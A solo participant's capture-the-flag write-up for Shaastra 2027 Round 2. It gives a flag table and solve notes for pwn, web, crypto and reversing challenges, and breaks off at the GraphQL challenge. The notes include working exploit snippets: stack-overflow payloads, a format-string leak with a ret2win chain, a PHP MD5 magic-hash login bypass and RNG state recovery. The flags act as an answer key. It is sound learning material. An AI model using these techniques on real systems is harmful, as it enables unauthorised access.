# Shaastra 2027 CTF · Round 2

**Team:** Lesgo  
**Participant:** Sourav Kumar (solo)

## Challenges

| Challenge | Flag |
| --- | --- |
| Git World | `Shaastra{m@ster_!n_g1t_commit}` |
| Time Capsule | `Shaastra{time.is.not.a.secret.key.2b9f}` |
| [Maze_puzzle](#maze_puzzle) | `Shaastra{y0u_3sc4p3d_th3_gl4d3_n0w_run_m4z3_runn3r}` |
| [ERROR 404!](#error-404) | `Shaastra{th3_c4k3_w4s_4_l13_but_th3_0v3rfl0w_w4s_r34l}` |
| [Php Login](#php-login) | `Shaastra{w0w_u_g03_y03r_a45w3r}` |
| [Constant Time](#constant-time) | `Shaastra{no.inverse.no.nonlinearity.no.secret.a6d3}` |
| [Bananino (misc)](#bananino-misc) | `Shaastra{k3y_g3n_m4k3s_m3_d1zzy}` |
| [Quorum (crypto)](#quorum-crypto) | `Shaastra{never.zero.is.never.random.c58e}` |
| [Laggy Tetris (web)](#laggy-tetris-web) | `Shaastra{n3v3r_g0nn4_g1v3_y0u_4n_I_p13c3}` |
| [DYnasty (pwn)](#dynasty-pwn) | `Shaastra{th3_n0rth_r3m3mb3rs_3v3ry_r3turn_4ddr3ss}` |
| [Aetherion Dynamics (web)](#aetherion-dynamics-web) | `Shaastra{Wh1ch_D3v_L3ft_D3bug_M0d3_F1r3_H1m}` |
| [404 (web)](#404-web) | `Shaastra{th353_4r3_n0t_th3_p4g3s_y0u_4r3_l00k1ng_f0r}` |
| Every Clue Counts | — |
| Scan Mania | `Shaastra{Th!s_1s_the_fl@g}` |
| Judgment Day | `Shaastra{end.of.the.world.secret}` |
| Torsion | `Shaastra{s3lf_r3wr1t1ng_0pc0d3s}` |

## My solve notes

<!--
Copy the section below for each challenge. Link the challenge name in the
table to its heading. Use — for an unknown flag. Remove unused prompts.

### [Challenge name]

**What I noticed**

[Goal, supplied files and the clue that stood out]

**What I tried**

[Steps in my own words, including any failed attempts that changed my approach]

**What helped me**

[References, tools and any assistance I used]

**How I checked the result**

[Working directory, commands I actually ran, relevant output and verification]

[Link to the script or supporting file under challenges/<challenge name>/]
-->

### Maze_puzzle

**What I noticed**

- Category/prompt: `misc/Maze_puzzle` (Shaastra, 100 pts). "You wake up inside a dark labyrinth..." Only interface is a live terminal service: `nc 34.14.161.157 5002`. Navigate with `w/s/a/d`. Some directions blocked by walls, some let you move/backtrack, some wrong turns end the run. Goal: reach exit for flag.
- No binary/files given, so the "map" has to be learned by interacting with the server.

**What I tried**

1. Probed the service manually with a small Python socket script to understand the protocol (see commands below).
   - Banner: `You wake up inside a dark labyrinth. Navigate using w/s/a/d.` then `Start. (exits: 1)` then `Move>`.
   - Sent `w`/`a`/`s` from start: `Blocked by a wall.` (position unchanged).
   - Sent `d` from start: `Moved. (exits: 2)`.
2. Confirmed responses observed:
   - `Blocked by a wall.\nMove>` — no position change.
   - `Moved. (exits: N)\nMove>` — moved into a room with `N` exits (including the way back).
   - `You're trapped!\n` — wrong turn / trap room; the run ends (connection closes / no prompt). This matches "certain wrong turns will end your run on the spot".
   - `Exit reached! Flag: Shaastra{...}` — goal.
3. Wrote a DFS explorer (`challenges/Maze_puzzle/solve_maze.py`) that:
   - keeps a single TCP connection and explores with DFS (order `w,d,s,a`),
   - never steps back to the parent except deliberate backtrack (`OPP` map),
   - on `Blocked by a wall` stays in place; on `Moved` recurses then backtracks,
   - on trap/death records the path-from-start that triggered the trap in `/tmp/maze_state.json` and reconnects (because the server kills the session),
   - on reconnect re-explores but skips known trap paths, so it can safely map around traps.
4. First full run hit one trap at path `ddssssddwwwwdd` (`You're trapped!`), marked it, reconnected, and continued.

**What helped me**

- Plain Python `socket` + a small DFS/backtracking script (no external deps). The key observation was: traps kill the connection, so the solver must persist trap paths across reconnects and re-walk the maze.

**How I checked the result**

- Working directory: `/Users/itz_sour4v/CODING/MyCTFAI/Round-2`
- Probe (protocol discovery):
  - `python3 /tmp/probe_maze.py` (connected, read banner)
  - `python3 /tmp/probe2.py` (tried `w`,`s` from start -> blocked)
  - `python3 /tmp/probe3.py` (tried `a`,`d`,`w`,`s` from start -> `a` blocked, `d` => `Moved. (exits: 2)`)
- Solve:
  - `python3 challenges/Maze_puzzle/solve_maze.py --reset` (re-explored; logged moves)
  - Final run output (tail): `d -> Moved. (exits: 2)` ... `s -> Exit reached! Flag: Shaastra{y0u_3sc4p3d_th3_gl4d3_n0w_run_m4z3_runn3r}` then `FLAG FOUND!!!`
  - Confirmed path/flag with a clean run using learned traps: `python3 /tmp/maze_solve5.py` => `PATH: ddssssddddddssddddssssss` and flag printed.
- Verification: flag is in the required format `Shaastra{...}` and was returned by the live service itself.

**Supporting files**

- Solver script: [`challenges/Maze_puzzle/solve_maze.py`](challenges/Maze_puzzle/solve_maze.py)
- Key code (DFS + trap-aware reconnect):
  ```python
  OPP = {"w": "s", "s": "w", "a": "d", "d": "a"}
  DIRS = ["w", "d", "s", "a"]  # exploration order
  # ... inside DFS over a single TCP connection:
  conn.send(d)
  resp = conn.recv_until_prompt(timeout=4)
  if has_flag(resp):           # "Exit reached! Flag: Shaastra{...}"
      ...
  if is_dead(resp):            # "You're trapped!" kills the run
      trap_paths.add(tuple(path + [d]))   # remember and reconnect
      save_state(...)
      return reconnect_and_retry()
  if is_blocked(resp):         # "Blocked by a wall." (no move)
      continue
  if is_moved(resp):           # "Moved. (exits: N)"
      path.append(d); dfs(); backtrack(OPP[d])
  ```

### ERROR 404!

**What I noticed**

- Category/prompt: `pwn/ERROR 404!` (Shaastra, 200 pts). Internal auth gate; logging in with our username throws `ERROR 404!` and shuts us out. "Only an administrator with the right access level can retrieve the secret file." Provided binary: `err`. Live service: `nc 34.14.161.157 5001`. Flag format `Shaastra{...}`.
- Local file: `challenges/ERROR 404!/err`.

**What I tried**

1. Basic recon on the binary:
   - `file err` -> `ELF 64-bit LSB executable, x86-64 ... dynamically linked ... not stripped` (has debug_info, no stack protector per strings/build flags visible: `-fno-stack-protector`).
   - `strings -t x -n 2 err | grep ...` revealed key strings: `Enter your username: `, `%s`, `r`, `flag.txt`, `y0u'v3 g0t 1t ! Fl@g: %s`, `flag.txt missing on server`, `Error 404 !`.
2. Disassembled with objdump (`objdump -d -M intel err`):
   - `main` (0x4011f6) just calls `vuln()` (0x40120a).
   - `vuln()`:
     - `sub rsp, 0xd0` (stack frame), `mov dword ptr [rbp-0x4], 0` (access_level = 0)
     - prints prompt, `fflush(stdout)`
     - `lea rax, [rbp-0x50]` ; `scanf("%s", rax)`  — **reads username into 0x50-byte stack buffer with NO bounds check**
     - compares `dword ptr [rbp-0x4]` with `0x539` (1337)
     - if equal: `fopen("flag.txt","r")`, `fgets` into `rbp-0xd0` (128 bytes), `printf("y0u'v3 g0t 1t ! Fl@g: %s", buf)`, `fclose`
     - else: `puts("Error 404 !")`
3. Computed overflow offset: buffer starts at `rbp-0x50`, access_level is at `rbp-0x4` => distance = `0x50 - 0x4 = 0x4c = 76` bytes. So 76 bytes of padding overwrite up to just before `access_level`, next 4 bytes overwrite `access_level`.
4. Crafted payload: `b"A"*76 + p32(0x539)` and sent to the live service.

**What helped me**

- `objdump -d -M intel` (already on macOS) + `strings` for quick static RE; no pwntools needed at runtime (used plain `socket`+`struct` for the exploit). The clue "access level" / "administrator" mapped directly to the `cmp dword ptr [rbp-0x4], 0x539` gate.

**How I checked the result**

- Working directory: `/Users/itz_sour4v/CODING/MyCTFAI/Round-2/challenges/ERROR 404!`
- Recon:
  - `file err` (ELF64, not stripped, no stack protector)
  - `strings -t x -n 2 err | grep ...` (found flag.txt / "Fl@g" / "Error 404!" strings)
  - `objdump -d -M intel err | sed -n '...main/vuln...'` (confirmed scanf("%s") overflow into access_level compared to 0x539)
- Live exploit:
  - `python3 -c "<socket script>"` / `python3 'challenges/ERROR 404!/solve_err.py'`
  - Output:
    ```
    Enter your username: 
    y0u'v3 g0t 1t ! Fl@g: Shaastra{th3_c4k3_w4s_4_l13_but_th3_0v3rfl0w_w4s_r34l}
    ```
- Verification: flag returned by the live service in the required `Shaastra{...}` format.

**Supporting files**

- Binary (provided): [`challenges/ERROR 404!/err`](challenges/ERROR%20404!/err)
- Exploit script: [`challenges/ERROR 404!/solve_err.py`](challenges/ERROR%20404!/solve_err.py)
- Key code (the vuln, from disassembly) and exploit:
  ```c
  // vuln() decompiled logic (from objdump):
  // char buf[0x4c];            // at rbp-0x50
  // int  access_level = 0;     // at rbp-0x4
  // printf("Enter your username: ");
  // scanf("%s", buf);          // <-- no bounds check (stack buffer overflow)
  // if (access_level == 0x539) { fopen("flag.txt","r"); fgets; printf flag; }
  // else puts("Error 404 !");
  ```
  ```python
  # exploit (solve_err.py)
  import socket, struct
  payload = b"A" * 76 + struct.pack("<I", 0x539)  # 0x50-0x4 = 76 bytes to access_level
  s.sendall(payload + b"\n")                      # -> prints flag
  ```

### Php Login

**What I noticed**

- Category/prompt: `web/Php Login` (Shaastra, 200 pts). "SHAASTRA LEGACY VAULT — Authentication Node v0.9.4. The system status banner brags that encryption is MD5. Maybe that's not just a joke." URL: `http://34.14.161.157:8084`. Flag format `Shaastra{...}`.
- Page is a single password form ("Administrator Password" / UNLOCK VAULT). Footer: `SYSTEM STATUS: ONLINE | ENCRYPTION: MD5 (DEPRECATED)`. HTML comment: `<!-- Dev Note: The system hash is currently set to figure it out. Need to update to bcrypt soon. -->`

**What I tried**

1. Fetched the page (`curl http://34.14.161.157:8084/`) and confirmed it's a POST password form, MD5 mentioned.
2. Tested wrong password -> `Access Denied! Incorrect password.`
3. Probed for source disclosure (`/index.php.bak`, `/index.phps`, `?source`) — all 404 / no leak.
4. Sent `password[]=1` (array) to trigger a type error and learn the backend logic:
   - Response: `Fatal error: Uncaught TypeError: md5(): Argument #1 ($string) must be of type string, array given in /var/www/html/index.php:14` (stack shows `md5(Array)` at index.php line 14).
   - This confirms server does something like `if (md5($_POST['password']) == $stored_hash) ...`
5. Combined with "MD5 (DEPRECATED)" + "figure it out" hint: classic PHP loose-comparison / **MD5 magic hash** issue. In PHP `==` (loose) comparison, strings like `"0e123..."` are interpreted as scientific notation (0). So any two strings whose MD5 is `0e` followed by only digits compare as equal (`0 == 0`).
6. Used a known MD5 magic-hash plaintext as the password.

**What helped me**

- The `password[]=1` type error (leaked `md5($_POST['password'])` on line 14) + the MD5/ "figure it out" hint. Known magic-hash wordlist values (e.g. `240610708`).

**How I checked the result**

- Working directory: `/Users/itz_sour4v/CODING/MyCTFAI/Round-2`
- Recon:
  - `curl -i -s http://34.14.161.157:8084/` (saw form, MD5 note, "figure it out" comment)
  - `curl -s -X POST http://34.14.161.157:8084/ -d "password=test"` -> `Access Denied! Incorrect password.`
  - `curl -s -X POST http://34.14.161.157:8084/ -d "password[]=1"` -> leaked `md5(Array)` TypeError at `/var/www/html/index.php:14`
- Exploit:
  - Verified magic hashes locally: `python3 -c "import hashlib; print(hashlib.md5(b'240610708').hexdigest())"` -> `0e462097431906509019562988736854` (true `0e<digits>`)
  - `curl -s -X POST http://34.14.161.157:8084/ -d "password=240610708"`
  - Response contained: `Access Granted! Welcome back. Flag: Shaastra{w0w_u_g03_y03r_a45w3r}`
- Verification: flag in required `Shaastra{...}` format, returned by the live service.

**Supporting files**

- Solver: [`challenges/Php Login/solve_phplogin.py`](challenges/Php%20Login/solve_phplogin.py)
- Key code / evidence:
  ```text
  # Leaked by password[]=1:
  Fatal error: Uncaught TypeError: md5(): Argument #1 ($string) must be of type string, array given in /var/www/html/index.php:14
  # => backend: md5($_POST['password']) compared with stored hash (loose ==)
  ```
  ```python
  # MD5 "magic hash": 0e... (all digits) == 0 in PHP loose comparison
  import hashlib
  pw = "240610708"
  print(hashlib.md5(pw.encode()).hexdigest())  # 0e462097431906509019562988736854
  # POST password=240610708 -> Access Granted + flag
  ```

### Constant Time

**What I noticed**

- Category/prompt: `crypto/Constant Time` (Shaastra, 154 pts). "After a cache-timing audit, an engineer rewrote AES so the S-box is computed with bit operations instead of a lookup table. They also removed \"the slow part\". The team encrypted a public memo and the prize-vault code with the new library and the same key. The key is gone, but the files are not." Flag format `Shaastra{...}` (case-sensitive).
- Downloaded zip: `challenges/Constant Time/c2_constant_time.zip` (extracted to `challenges/Constant Time/`). Files: `ctaes.py` (the "constant-time AES-128" library), `memo.txt` (public memo, plaintext), `memo.txt.enc`, `vault.txt.enc`.

**What I tried**

1. Read `ctaes.py`. Key observations from the code/comments:
   - "dropped the GF(2^8) inversion step too - it was the slow part, and the affine transform alone already scrambles the bits nicely. Everything else is textbook AES-128."
   - S-box is ONLY the AES affine transform (no inverse): `sbox(x) = x ^ rotl(x,1)^rotl(x,2)^rotl(x,3)^rotl(x,4) ^ 0x63`. It's a pure bit-permutation/affine map over GF(2).
   - Key schedule uses this same SBOX; rounds are standard (SubBytes/ShiftRows/MixColumns/AddRoundKey), ECB, PKCS#7. Same key used for memo and vault.
2. Cryptanalytic insight: with no GF(2^8) inverse, the S-box is affine over GF(2), so SubBytes is affine, and the whole block cipher (linear MixColumns/ShiftRows + XOR key schedule) becomes an **affine map** over GF(2): `C = M * K ^ b` for a fixed plaintext P (M, b depend on P/key-schedule structure but M is a linear function of key bits through the affine structure; equivalently `Enc_K(P)` is affine in K bits). That means one known plaintext-ciphertext block gives 128 linear equations in 128 key bits -> solve with Gaussian elimination.
3. Implemented solver (`solve_ctaes.py`):
   - Treat 128-bit key as a bit vector K.
   - Compute `g(0) = Enc_{0}(P0)` and columns `M*e_j = Enc_{e_j}(P0) ^ g(0)` (128 encryptions).
   - Solve `M*K = C0 ^ g(0)` over GF(2) (Gaussian elimination, rank 128).
   - Verify recovered key encrypts all memo blocks to `memo.txt.enc`, then decrypt `vault.txt.enc`.

**What helped me**

- The source `ctaes.py` made the bug explicit (missing inversion = affine S-box = linearized cipher). Standard affine/linear-cryptanalysis-over-GF2 reasoning; no heavy libs needed.

**How I checked the result**

- Working directory: `/Users/itz_sour4v/CODING/MyCTFAI/Round-2`
- Inspect: `sed -n '1,260p' 'challenges/Constant Time/ctaes.py'`; confirmed memo/vault sizes (172/176/112 bytes).
- Solve:
  - `python3 'challenges/Constant Time/solve_ctaes.py'`
  - Output:
    ```
    rank: 128
    key: 76bba2c68c5ad5edb0aa0eef76413e46
    memo verifies: True
    PRIVATE // prize vault release code
    code: Shaastra{no.inverse.no.nonlinearity.no.secret.a6d3}
    do not forward.
    ```
- Verification: recovered key re-encrypts every memo block exactly (matches `memo.txt.enc`); decrypted vault yields a readable plaintext containing the flag in required `Shaastra{...}` format.

**Supporting files**

- Given: [`challenges/Constant Time/ctaes.py`](challenges/Constant%20Time/ctaes.py), [`memo.txt`](challenges/Constant%20Time/memo.txt), [`memo.txt.enc`](challenges/Constant%20Time/memo.txt.enc), [`vault.txt.enc`](challenges/Constant%20Time/vault.txt.enc)
- Solver: [`challenges/Constant Time/solve_ctaes.py`](challenges/Constant%20Time/solve_ctaes.py)
- Key code (core of solver):
  ```python
  # S-box is affine => whole AES is affine in key bits: C = M*K ^ b
  b0 = block_to_bits(enc_with_key(bytes(16)))          # g(0)
  M_cols = [xor_bits(block_to_bits(enc_with_key(e_j)), b0) for e_j in basis]  # 128 cols
  # solve M*K = C0 ^ b0 over GF(2) via Gaussian elimination -> 128-bit key
  key = solve_gf2(M_cols, xor_bits(block_to_bits(C0), b0))  # rank 128
  vault = decrypt_ecb(vault_enc, key)  # -> flag
  ```

### Bananino (misc)

**What I noticed**

- Category/prompt: `misc/Bananino` (Shaastra, 165 pts). A license checker binary; "No server is involved. Everything you need is in the attached file. Run it on Linux or WSL: `chmod +x bananino && ./bananino`". Rules: understand the program (no blind brute force), flag is printed by the program once given the correct input. Flag format `Shaastra{...}`.
- File: `challenges/bananino` (copied to `challenges/challenge_7_bananino/bananino`). `file` => `ELF 64-bit LSB pie executable, x86-64 ... stripped`.

**What I tried**

1. Recon: `strings` showed `Enter license key: `, `Invalid key.`, `License accepted. Your reward: `. Disassembled with `objdump -d -M intel` (main at 0x123c).
2. Reversed the checks in `main`:
   - reads up to 0x40 bytes (`fgets`), strips `\n` (`strcspn`).
   - length must be exactly `0xc` (12). Otherwise "Invalid key."
   - charset per char (validator @ 0x1209): allowed if `'A'..'Z'` or `'0'..'9'` (so `[A-Z0-9]`).
   - pair/chain constraint over 11 pairs (`i=0..10`): `(3 * key[i] + key[i+1]) & 0xFF == table[i]`, where `table` is 11 bytes at `.rodata+0x20` (`0x2020`): `29 ef 35 eb 49 2c e6 1b ea 31 24`.
   - XOR checksum: XOR of all 12 key bytes == `0x09`.
   - On success prints "License accepted. Your reward: " then decrypts a 32-byte blob at `.rodata+0x40` (`0x2040`) as: `out[i] = enc[i] ^ key[i % 12] ^ (7*i)`, printed via `putchar`.
3. Key recovery (no brute force over full 36^12 space): the chain constraint means choosing `key[0]` determines `key[1]..key[11]` uniquely (`key[i+1] = (table[i] - 3*key[i]) & 0xFF`), and we only keep candidates where every byte stays in `[A-Z0-9]` and the XOR checksum holds. Only 36 choices for `key[0]` -> 1 solution.
4. Decrypted the embedded flag blob with the recovered key.

**What helped me**

- `strings` + `objdump` (static RE). The linear chain constraint collapses the search to 36 candidates.

**How I checked the result**

- Working directory: `/Users/itz_sour4v/CODING/MyCTFAI/Round-2`
- Recon:
  - `file challenges/challenge_7_bananino/bananino`
  - `strings -n 4 .../bananino | head`
  - `objdump -d -M intel .../bananino` (main/validator) and `objdump -s -j .rodata .../bananino` (dumped table/blob)
- Solve:
  - `python3 challenges/challenge_7_bananino/solve_bananino.py`
  - Output:
    ```
    valid keys (1):
       R3V3RS3M4NGO
      flag: Shaastra{k3y_g3n_m4k3s_m3_d1zzy}
    ```
- Verification: the decrypted output is exactly what the binary prints (`putchar` loop over the 32-byte blob with the accepted key), and it is in `Shaastra{...}` format. (Binary is a Linux ELF; solved by reversing + reproducing the check/decrypt logic.)

**Supporting files**

- Binary: [`challenges/challenge_7_bananino/bananino`](challenges/challenge_7_bananino/bananino)
- Solver: [`challenges/challenge_7_bananino/solve_bananino.py`](challenges/challenge_7_bananino/solve_bananino.py)
- Key code (from RE / solver):
  ```python
  TABLE = bytes.fromhex("29 ef 35 eb 49 2c e6 1b ea 31 24")  # pair constraint
  # chain: key[i+1] = (TABLE[i] - 3*key[i]) & 0xFF, key in [A-Z0-9], xor(all)==0x09
  # => unique key: R3V3RS3M4NGO
  ENC = bytes.fromhex("01 5c 39 47 3d 04 6b 1d 77 1a 32 7b 59 0f 07 34 7d 49 79 a3 8b ae 82 83 c9 c3 84 bf ec e2 98 e9")
  flag = bytes((7*i) ^ ENC[i] ^ key[i % 12] for i in range(len(ENC))).decode()
  # Shaastra{k3y_g3n_m4k3s_m3_d1zzy}
  ```

### Quorum (crypto)

**What I noticed**

- Category/prompt: `crypto/Quorum` (Shaastra, 156 pts). "The prize vault key is split between five custodians. Any three of them can open the vault; two on their own should learn nothing. To be extra careful, the shares are dealt again every hour. Meera and Kabir kept every share they were ever given, and nobody else is willing to help. Open the vault anyway." Flag format `Shaastra{...}` (case-sensitive).
- Zip: `challenges/Unconfirmed 891146.crdownload` (downloaded as c3_quorum) extracted to `challenges/Quorum/`. Files: `quorum.py`, `shares_meera.csv` (1080 rows, custodian x=2), `shares_kabir.csv` (1080 rows, custodian x=5), `vault.enc`.

**What I tried**

1. Read `quorum.py`:
   - Shamir secret sharing over GF(2^8) (AES poly 0x11B), `THRESHOLD = 3`, `CUSTODIANS = (1,2,3,4,5)`. Key is 32 bytes, split **byte-at-a-time**; `f(0)=key byte`.
   - `deal()`: for each byte `coeffs = [byte] + [1 + secrets.randbelow(255) for _ in range(THRESHOLD-1)]` (degree-2 polynomial, fresh per deal). v1.2 changelog: "fix from the audit: some deals could be opened with fewer than three shares. Every deal now really needs three." => coefficients forced nonzero (`1..255`), never 0.
   - Shares re-dealt every hour, vault key stays the same. Vault sealed with AES-GCM (`nonce||tag||ct`), `unseal` verifies tag.
   - `shares_meera.csv` / `shares_kabir.csv` give (hour, x, share_hex) for x=2 and x=5 over 1080 hours.
2. Crypto insight:
   - Per byte, per hour: `y1 = k + a_h*x1 + b_h*x1^2`, `y2 = k + a_h*x2 + b_h*x2^2` in GF(2^8) (x1=2 Meera, x2=5 Kabir). Unknowns per hour are `a_h,b_h` (fresh) and `k` (constant across all hours) = 3 unknowns, 2 equations -> 2 shares alone are underdetermined for any single hour (as intended).
   - BUT the v1.2 "fix" leaks structure: `a_h, b_h ∈ {1..255}` (never 0). For a wrong guess of `k`, solving the 2x2 system gives `(a_h,b_h)` that look random in GF(256); probability they are both nonzero for one hour is (255/256)^2, so probability a wrong `k` survives all 1080 hours is ~((255/256)^2)^1080 ≈ 0.00021. Expect ~0.05 false positives per byte, ~1.7 total across 32 bytes — in practice exactly 1 candidate.
3. Wrote `solve_quorum.py`: for each byte, try all 256 `k` guesses, solve for `(a,b)` via precomputed 2x2 inverse over GF(2^8), reject if any `a==0 or b==0` across the 1080 hours. Got a unique key byte for every position; decrypted `vault.enc` with AES-GCM.

**What helped me**

- The v1.2 changelog + `1 + secrets.randbelow(255)` in source: "never zero" is the leak. Cross-hour consistency + nonzero-coeff filter.

**How I checked the result**

- Working directory: `/Users/itz_sour4v/CODING/MyCTFAI/Round-2`
- Inspect: `sed -n '1,320p' challenges/Quorum/quorum.py`; `wc -l`/`head` on the two share CSVs (1081 lines each = 1080 hours).
- Solve:
  - `python3 challenges/Quorum/solve_quorum.py`
  - Output (summary): each of 32 bytes -> exactly 1 candidate; `key: 26974403911edd1dd5a2bbbe529716838a31412a8ecc058df622e15d4d327a23`; decrypted plaintext:
    ```
    PRIZE VAULT // release code
    code: Shaastra{never.zero.is.never.random.c58e}
    Change the code after the ceremony.
    ```
- Verification: AES-GCM tag verified (decrypt_and_verify succeeded) and plaintext contains the flag in required `Shaastra{...}` format.

**Supporting files**

- Given: [`challenges/Quorum/quorum.py`](challenges/Quorum/quorum.py), [`shares_meera.csv`](challenges/Quorum/shares_meera.csv), [`shares_kabir.csv`](challenges/Quorum/shares_kabir.csv), [`vault.enc`](challenges/Quorum/vault.enc)
- Solver: [`challenges/Quorum/solve_quorum.py`](challenges/Quorum/solve_quorum.py)
- Key code:
  ```python
  # per byte, per hour: y = k + a*x + b*x^2 over GF(2^8), a,b in {1..255} (never 0)
  # for guess k solve 2x2 for (a,b) using Meera(x=2), Kabir(x=5); reject if a==0 or b==0
  for k in range(256):          # try all key-byte guesses
      ok = all((a:=solve_ab(y1,y2,k)[0]) != 0 and solve_ab(y1,y2,k)[1] != 0
               for y1,y2 in zip(y1s,y2s))   # over 1080 hours
  # unique k per byte -> AES-GCM decrypt vault.enc -> flag
  ```

### Laggy Tetris (web)

**What I noticed**

- Category/prompt: `web/Laggy Tetris` (Shaastra, 416 pts). "The arcade cabinet in the back room has a terrible link to its controller: it only reads your buttons once every two seconds, but it reads everything you pressed. The house rules say clear 50 lines before the cabinet gets bored of you. Nobody has managed it by hand." Cabinet: `http://34.100.195.217:8081`. Download: `laggy-tetris-dist.tar.gz`.
- Extracted to `challenges/LaggyTetris/laggy-tetris/` (Rust source): `engine/src/lib.rs` (pure deterministic rules engine), `server/src/main.rs` (axum API), `web/index.html`.

**What I tried**

1. Read the engine (`engine/src/lib.rs`):
   - 10x20 board, 7-bag randomizer, SRS kicks, actions `L R X Z D H` (left/right/rotate cw/ccw/soft/hard-drop). Constants: `TARGET_LINES=50`, `MAX_WINDOWS=15` (15*2s = 30s), `MAX_ACTIONS_PER_WINDOW=64`, `GARBAGE_EVERY=2` (a garbage row after every 2nd window), `OPENING_BAGS=6`, `LEAKED_SCORES=4`.
   - RNG is xorshift128+ seeded from 16 bytes (`[a,b]` u64 LE). `new()` first emits 4 "high score" outputs (`next() >> 12`, top 52 bits) shown to client, then deals 6 opening 7-bags. Future bags come from the same RNG; garbage hole is also `rng.below(10)`.
   - A window = apply queued actions in order, then gravity/end_window (move down or lock, +garbage on even windows, lose at >MAX_WINDOWS).
2. Read the server (`server/src/main.rs`):
   - `POST /api/start {}` -> returns `{token, deal, scores, window_ms:2000, max_windows:15, target_lines:50, max_actions:64}`. Seed is derived from HMAC(token_secret) (not exposed) but the 4 `scores` leak the first 4 RNG outputs.
   - `POST /api/play {token, windows:[...]}` -> enforces timing (window k only after k*2s elapsed), sessions are append-only (can't rewrite past windows), replays from seed and returns board/status; on win returns `flag`.
3. Exploit = recover RNG state from the 4 leaked score outputs, then fully simulate & plan.
   - Modeled xorshift128+ in Z3 (bitvector). 4 outputs * 52 known top bits = 208 bits of constraint on 128-bit state -> solved uniquely (`sat`, ~0.1s). Verified recovered state reproduces both `scores` and the full `deal`.
   - Ported the engine to Python (deterministic, matching Rust logic: bag, SRS kicks, lock/clear, garbage, window/gravity) so I could plan offline.
   - Wrote a planner: enumerate reachable landings (BFS over L/R/rotations, hard-drop) and pick by heuristic (maximize line clears, heavily penalize holes/height/bump/row-transitions; small lookahead). This places many pieces per window (hard drops are short action strings) to outpace garbage and reach 50 lines within 15 windows.
   - Planned offline (won in 9 windows, 50 lines in simulation), then submitted windows incrementally to `/api/play` respecting the 2s-per-window timing.

**What helped me**

- The source giveaway: RNG is xorshift128+ and the server *leaks 4 raw outputs* as "high-score table" (`LEAKED_SCORES=4`, `rng.next() >> 12`). xorshift128+ state is recoverable from partial outputs with Z3. Once state is known the whole piece stream + garbage holes are deterministic, so a simple heuristic planner is enough.

**How I checked the result**

- Working directory: `/Users/itz_sour4v/CODING/MyCTFAI/Round-2`
- Recon: read `challenges/LaggyTetris/laggy-tetris/engine/src/lib.rs` and `server/src/main.rs`; confirmed live API: `curl -s http://34.100.195.217:8081/api/start -X POST -H 'content-type: application/json' -d '{}'` returned token/deal/scores.
- RNG recovery sanity check: `python3 /tmp/solve_rng2.py` -> `sat`, recovered state reproduced scores and deal exactly (`match deal True`).
- Planner+submit: `python3 /tmp/solve_tetris_submit.py` (plan then live submit). Plan: won in 9 windows / 50 lines. Live server response (final): `status= won lines= 50 windows= 8` and `FLAG: Shaastra{n3v3r_g0nn4_g1v3_y0u_4n_I_p13c3}`.
- Verification: flag returned by the live cabinet server in required `Shaastra{...}` format.

**Supporting files**

- Given source: [`challenges/LaggyTetris/laggy-tetris/engine/src/lib.rs`](challenges/LaggyTetris/laggy-tetris/engine/src/lib.rs), [`server/src/main.rs`](challenges/LaggyTetris/laggy-tetris/server/src/main.rs), [`web/index.html`](challenges/LaggyTetris/laggy-tetris/web/index.html)
- Solver (RNG recovery + engine port + planner + submit): [`challenges/LaggyTetris/solve_laggy_tetris.py`](challenges/LaggyTetris/solve_laggy_tetris.py)
- Key code:
  ```python
  # recover xorshift128+ state from 4 leaked (next()>>12) scores via Z3
  out, ns0, ns1 = z3_next(cur0, cur1)        # xorshift128+ step (bitvectors)
  solver.add(LShR(out, 12) == BitVecVal(sc, 64))
  # => unique 128-bit state; reproduces deal & future bags/garbage holes

  # then plan: BFS landings + hard-drop, heuristic (lines++ , holes/height--), 1-ply lookahead
  windows, gend = plan(g)  # -> 50 lines within 15 windows (simulated)
  # submit incrementally to /api/play respecting 2s/window timing -> server returns flag
  ```

### DYnasty (pwn)

**What I noticed**

- Category/prompt: `pwn/DYnasty` (Shaastra, 227 pts). "An old-guard gatekeeper... echoes back who you claim to be, asks for one more word... no source code." Download binary `DYnasty`, exploit `nc 34.100.195.217 5000`. Flag format `Shaastra{...}`.
- Binary: `file challenges/DYnasty` -> ELF 64-bit LSB PIE x86-64, dynamically linked, **not stripped**. Strings/symbols: `system`, `cat D_A_flag.txt`, `Enter input:` / `Enter input again:`, `%s`, and functions `main`, `_Z4vulnv` (`vuln`), `_Z2pfv` (`pf`).

**What I tried**

1. Disassembled (`objdump -d -M intel`): `pf` (0x1169) calls `system("cat D_A_flag.txt")` (win). `vuln` (0x117f) does `scanf("%s", buf@rbp-0x40)` -> `printf(buf)` (echoes input as format string) -> prints "Enter input again:" -> `scanf("%s", buf@rbp-0x40)` again, then returns. No stack canary (`__stack_chk_fail` absent).
2. Two vulns: (a) **format-string leak** via `printf(buf)` on first input; (b) **stack buffer overflow** via second `scanf("%s")` into 64-byte buffer (`rbp-0x40`, ret at +0x48 => 72-byte offset to RIP).
3. Leak PIE with `%15$p` (return-site pointer) -> base = leak - 0x120c, `pf = base+0x1169`, `ret = base+0x101a` (alignment). Second input: `b"A"*72 + p64(ret) + p64(pf)`.

**How I checked the result**

- Working directory: `/Users/itz_sour4v/CODING/MyCTFAI/Round-2`
- Recon: `file challenges/DYnasty`; `strings -n 4 ... | tail`; `objdump -d -M intel ...` / `objdump -s -j .rodata ...`.
- Live exploit:
  - `python3 challenges/DYnasty_chal/solve_dynasty.py`
  - Output: `Shaastra{th3_n0rth_r3m3mb3rs_3v3ry_r3turn_4ddr3ss}`

**Supporting files**

- Binary: [`challenges/DYnasty_chal/DYnasty`](challenges/DYnasty_chal/DYnasty) (copy of downloaded `challenges/DYnasty`)
- Solver: [`challenges/DYnasty_chal/solve_dynasty.py`](challenges/DYnasty_chal/solve_dynasty.py)
- Key code:
  ```python
  r.sendline(b"%15$p")                      # fmt leak
  leak = int(re.search(rb'0x[0-9a-f]+', data).group(0),16)
  base = leak - 0x120c; ret = base+0x101a; pf = base+0x1169
  r.sendline(b"A"*72 + p64(ret) + p64(pf))   # ret2win -> system("cat D_A_flag.txt")
  ```

### Aetherion Dynamics (web)

**What I noticed**

- Category/prompt: `web/Aetherion Dynamics` (Shaastra, 189 pts). "Aetherion Dynamics... Day one... EMPLOYEE badge on the company's shiny internal API. The company's real secret is strictly for managers... not every developer cleaned up after themselves." URL `http://34.100.195.217:8083`. Flag format `Shaastra{...}`.
- Landing page is static corporate marketing (Flask/Werkzeug 2.2.3, Python 3.10; issues `session` cookie). `/graphql` responds (400 "Must provide query string") -> GraphQL endpoint.

